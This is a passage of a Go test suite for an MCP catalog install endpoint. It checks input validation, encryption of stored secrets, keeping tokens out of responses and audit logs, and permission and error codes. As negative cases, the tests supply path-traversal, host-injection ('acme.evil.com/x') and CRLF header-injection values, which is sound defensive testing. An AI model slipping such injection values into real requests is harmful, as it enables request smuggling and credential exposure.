			"params":  []any{map[string]any{"key": "workspace", "label": "工作区", "required": true}},
			"headers": []any{map[string]any{"name": "Authorization", "label": "访问令牌", "template": "Bearer {value}", "required": true, "secret": true}}}}
	if c, b := e.call("POST", api5+"/platform/catalog/items", tok, map[string]any{"items": []any{item}}); c != 201 {
		t.Fatalf("加入: %d %s", c, b)
	}
	const secret = "ghp_TOPSECRETVALUE0123456789"
	post := func(tk string, body map[string]any) (int, string) {
		c, b := e.call("POST", api5+"/catalog/mcp/demo-remote/install", tk, body)
		return c, string(b)
	}
	// 缺必填：只提字段名
	if c, b := post(user, map[string]any{"params": map[string]string{"workspace": "acme"}}); c != 400 || !strings.Contains(b, "catalog.param_missing") || !strings.Contains(b, "访问令牌") {
		t.Fatalf("缺令牌应 400: %d %s", c, b)
	}
	if c, b := post(user, map[string]any{"headers": map[string]string{"Authorization": secret}}); c != 400 || !strings.Contains(b, "工作区") || strings.Contains(b, secret) {
		t.Fatalf("缺参数应 400 且不回显密钥: %d %s", c, b)
	}
	// 非法参数值：不能夹带路径 / 主机
	for _, bad := range []string{"a/b", "../x", "acme.evil.com/x", "a b", "a?b=1", "a#b", "x@y/z", ""} {
		if c, b := post(user, map[string]any{"params": map[string]string{"workspace": bad}, "headers": map[string]string{"Authorization": secret}}); c != 400 {
			t.Fatalf("参数 %q 应 400，得到 %d %s", bad, c, b)
		} else if strings.Contains(b, secret) {
			t.Fatalf("错误信息不应含密钥：%s", b)
		}
	}
	// 未声明的参数 / 请求头一律拒绝（不能借安装接口塞任意请求头）
	if c, _ := post(user, map[string]any{"params": map[string]string{"workspace": "acme", "other": "1"}, "headers": map[string]string{"Authorization": secret}}); c != 400 {
		t.Fatalf("未声明参数应 400，得到 %d", c)
	}
	if c, _ := post(user, map[string]any{"params": map[string]string{"workspace": "acme"}, "headers": map[string]string{"Authorization": secret, "X-Evil": "1"}}); c != 400 {
		t.Fatalf("未声明请求头应 400，得到 %d", c)
	}
	if c, _ := post(user, map[string]any{"params": map[string]string{"workspace": "acme"}, "headers": map[string]string{"Authorization": "a\r\nX-Injected: 1"}}); c != 400 {
		t.Fatalf("换行注入应 400，得到 %d", c)
	}
	if c, _ := post(user, map[string]any{"name": "bad name!", "params": map[string]string{"workspace": "acme"}, "headers": map[string]string{"Authorization": secret}}); c != 400 {
		t.Fatalf("非法名称应 400，得到 %d", c)
	}
	// 成功：响应不含密钥；库里是密文；列表只返回请求头名称；地址为替换后的结果
	c, b := post(user, map[string]any{"params": map[string]string{"workspace": "acme"}, "headers": map[string]string{"Authorization": secret}})
	if c != 201 || strings.Contains(b, secret) {
		t.Fatalf("安装: %d %s", c, b)
	}
	id := jsonOf[struct{ ID string }]([]byte(b)).ID
	var enc []byte
	var u, catID string
	_ = e.s.DB.QueryRow(context.Background(), `SELECT headers_enc, url, catalog_id FROM mcp_installs WHERE id=$1`, id).Scan(&enc, &u, &catID)
	if len(enc) == 0 || bytes.Contains(enc, []byte(secret)) || u != "https://catalog-test.invalid/acme/mcp" || catID != "demo-remote" {
		t.Fatalf("存储不对：url=%s cat=%s", u, catID)
	}
	if plain, err := e.s.Vault.Open(enc); err != nil || !strings.Contains(plain, "Bearer "+secret) {
		t.Fatalf("密文应可用 Vault 解开并含模板拼好的值")
	}
	c, lb := e.call("GET", api5+"/mcp", user, nil)
	if c != 200 || strings.Contains(string(lb), secret) || !strings.Contains(string(lb), `"headerNames":["Authorization"]`) {
		t.Fatalf("列表不应回显密钥: %s", lb)
	}
	if c, lb = e.call("GET", api5+"/catalog/mcp?q=demo", user, nil); !strings.Contains(string(lb), `"installed":true`) || strings.Contains(string(lb), secret) {
		t.Fatalf("目录里应标记已安装: %s", lb)
	}
	var al string
	_ = e.s.DB.QueryRow(context.Background(), `SELECT coalesce(string_agg(detail::text, ' '), '') FROM audit_logs WHERE action='catalog.mcp.install'`).Scan(&al)
	if al == "" || strings.Contains(al, secret) {
		t.Fatalf("审计应有记录且不含密钥: %q", al)
	}
	// 同名再装 → 409；装到组织需要权限
	if c, _ := post(user, map[string]any{"params": map[string]string{"workspace": "acme"}, "headers": map[string]string{"Authorization": secret}}); c != 409 {
		t.Fatalf("同名应 409，得到 %d", c)
	}
	if c, _ := post(extMember(t, e, tok, "member@x.com"), map[string]any{"scope": "org", "name": "o1", "params": map[string]string{"workspace": "acme"}, "headers": map[string]string{"Authorization": secret}}); c != 403 {
		t.Fatalf("普通用户装到组织应 403，得到 %d", c)
	}
	// 不支持的类型：命令类、OAuth 类明确拒绝（422），不创建任何记录
	for _, id := range []string{"playwright", "mcp-filesystem", "notion-hosted", "sentry"} {
		c, b := e.call("POST", api5+"/catalog/mcp/"+id+"/install", user, map[string]any{})
		if c != 422 || !strings.Contains(string(b), "catalog.unsupported") {
			t.Fatalf("%s 应 422: %d %s", id, c, b)
		}
	}
	var n int
	_ = e.s.DB.QueryRow(context.Background(), `SELECT count(*) FROM mcp_installs WHERE name IN ('playwright','mcp-filesystem','notion-hosted','sentry')`).Scan(&n)
	if n != 0 {
		t.Fatal("不支持的条目不应创建记录")
	}
	if c, _ := e.call("POST", api5+"/catalog/mcp/nope/install", user, nil); c != 404 {
		t.Fatalf("不存在应 404，得到 %d", c)
	}
	// 内置的免密钥远程条目：不需要任何参数即可创建（连接失败只给警告）
	c, b2 := e.call("POST", api5+"/catalog/mcp/deepwiki/install", user, nil)
	if c != 201 {
		t.Fatalf("免密钥条目应可直接安装: %d %s", c, b2)
	}
	// 可选令牌的条目：不填也能装
	if c, b2 = e.call("POST", api5+"/catalog/mcp/context7/install", user, nil); c != 201 {
		t.Fatalf("可选令牌条目: %d %s", c, b2)
	}
	// 必填令牌的内置条目：不填 400
	if c, b2 = e.call("POST", api5+"/catalog/mcp/github-remote/install", user, nil); c != 400 {
		t.Fatalf("GitHub 必须提供令牌: %d %s", c, b2)
	}
}

func TestBuildMCPFromCatalogDirect(t *testing.T) {
	e := &catalogEntry{catalogItem: catalogItem{Install: catalogInstall{Type: "remote", URL: "https://h.test/{a}/m?k={b}",
		Params:  []catalogField{{Key: "a", Required: true}, {Key: "b", Required: true}},
		Headers: []catalogHeader{{Name: "X-Key", Template: "{value}", Required: false, Secret: true}}}}}
	u, h, err := buildMCPFromCatalog(e, &installBody{Params: map[string]string{"a": "x1", "b": "y:2"}, Headers: map[string]string{"x-key": "abc123"}})
	if err != nil || u != "https://h.test/x1/m?k=y%3A2" || h["X-Key"] != "abc123" {
		t.Fatalf("%q %v %v", u, h, err)
	}
	if _, h, err = buildMCPFromCatalog(e, &installBody{Params: map[string]string{"a": "x1", "b": "y"}}); err != nil || len(h) != 0 {
		t.Fatalf("可选头不填应省略：%v %v", h, err)
	}
}

// TestCatalogLiveGitHub 对真实 GitHub 逐个拉取并校验内置清单里的技能（默认跳过；设置 LUNARIS_LIVE_GITHUB=1 手动运行）。
// 匿名访问有限流，只对目录树发起少量 API 请求，文件内容走 raw.githubusercontent.com。
func TestCatalogLiveGitHub(t *testing.T) {
	if os.Getenv("LUNARIS_LIVE_GITHUB") != "1" {
		t.Skip("未设置 LUNARIS_LIVE_GITHUB=1")
	}
	e, _, _ := m5Setup(t)
	items, _ := loadBuiltinCatalog()
	for _, it := range items {
		if it.Kind != "skill" {
			continue
		}
		p, err := e.s.fetchSkillPack(context.Background(), it.Source, it.Install.Type == "skill-md")
		if err != nil {
			t.Errorf("%s: 拉取失败：%v", it.ID, err)
			continue
		}
		ps, err := parseSkillZip(p.Zip)
		if err != nil {
			t.Errorf("%s: 校验失败：%v", it.ID, err)
			continue
		}
		if p.License != "" && p.License != it.License {
			t.Errorf("%s: 目录许可证 %s 与技能自带 LICENSE 识别结果 %s 不一致", it.ID, it.License, p.License)
		}
		t.Logf("%s ok: name=%s files=%d bytes=%d skipped=%d license(file)=%s scan=%d", it.ID, ps.Name, p.Files, p.TotalLen, len(p.Skipped), p.License, len(ps.Findings))
	}
}
